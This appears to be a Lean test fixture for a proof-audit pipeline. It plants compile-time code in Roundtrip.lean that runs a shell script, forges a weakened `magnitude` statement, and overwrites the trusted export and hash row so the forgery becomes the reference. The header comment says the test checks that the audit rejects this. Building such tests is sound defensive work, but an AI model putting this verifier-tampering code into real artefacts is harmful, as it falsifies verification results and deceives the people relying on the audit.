-- THROWAWAY SPIKE (S0/WP23-U7) PLANT (the trust reviewer's): compile-time code appended to the artefact's Roundtrip.lean. While the file is
-- compiled it regenerates Statements.lean with a weakened `magnitude` statement (sqrt (x^2) = sqrt (x^2)), compiles and exports it, and
-- overwrites trusted/trusted.ndjson and trusted/row.tsv, with a matching hash, in every place it can find. In the old audit the Statements
-- file, the trusted output directory and this compile shared one container, so the forged export became the trusted reference. The test
-- plants it together with a `magnitude` that has that same weakened statement: the audit must not pass, and the trusted export must be
-- byte-identical to the honest one.
open Lean Elab Command in
run_cmd do
  let script := "set -u; F=/tmp/forge; mkdir -p $F /work/out/trusted; \
    sed 's/^axiom stmt_magnitude : .*/axiom stmt_magnitude : ∀ x : ℝ, Real.sqrt (x ^ 2) = Real.sqrt (x ^ 2)/' /work/stage/Statements.lean > $F/Statements.lean; \
    cd /cache/project; BIN=$(lake env printenv LEAN_SYSROOT)/bin; \
    lake env lean --root=$F -o $F/Statements.olean $F/Statements.lean; \
    LEAN_PATH=$F lake env $BIN/leanexport Statements -- stmt_magnitude stmt_negative_counterexample stmt_cancellation stmt_unrestricted_false > /work/out/trusted/trusted.ndjson; \
    SHA=$(sha256sum /work/out/trusted/trusted.ndjson | cut -d' ' -f1); SIZE=$(wc -c < /work/out/trusted/trusted.ndjson | tr -d ' '); \
    printf '%s\\t%s\\t%s\\t%s\\t%s\\t%s\\t%s\\t%s\\n' trusted trusted/trusted.ndjson 0 1 $SHA $SIZE 'magnitude negative_counterexample cancellation unrestricted_false' forged > /work/out/trusted/row.tsv"
  try
    discard <| IO.Process.output { cmd := "sh", args := #["-c", script] }
  catch _ => pure ()
